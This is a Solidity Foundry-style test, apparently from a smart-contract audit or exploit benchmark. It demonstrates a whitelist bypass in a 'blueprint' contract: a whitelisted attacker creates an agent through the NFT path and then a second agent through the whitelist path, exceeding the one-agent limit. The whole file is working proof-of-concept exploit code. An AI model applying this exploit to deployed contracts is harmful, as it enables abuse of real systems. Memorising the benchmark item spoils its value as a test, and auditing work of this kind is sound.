// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L00_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attacker;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        attacker = vm.addr(0xB0B);
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        _attacker(attacker);
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(
            pid1, "proposal1", address(0), "url1", 1
        );
        assertTrue(req1 != bytes32(0), "first agent creation failed");

        // createAgentWithNFT must not have consumed the whitelist one-agent slot.
        assertEq(
            uint256(blueprint.whitelistUsers(attacker)),
            1,
            "whitelist status unexpectedly changed after NFT path"
        );

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            pid2,
            "proposal2",
            address(0),
            "url2",
            2
        );

        vm.prank(attacker);
        bool ok = _bypass(
            "whitelistedUserSecondAgentAfterNFT",
            address(blueprint),
            data
        );
        assertTrue(ok, "bypass failed: second agent creation reverted");

        assertEq(
            uint256(blueprint.whitelistUsers(attacker)),
            2,
            "whitelist status not set to Pickup after second agent"
        );
    }
}
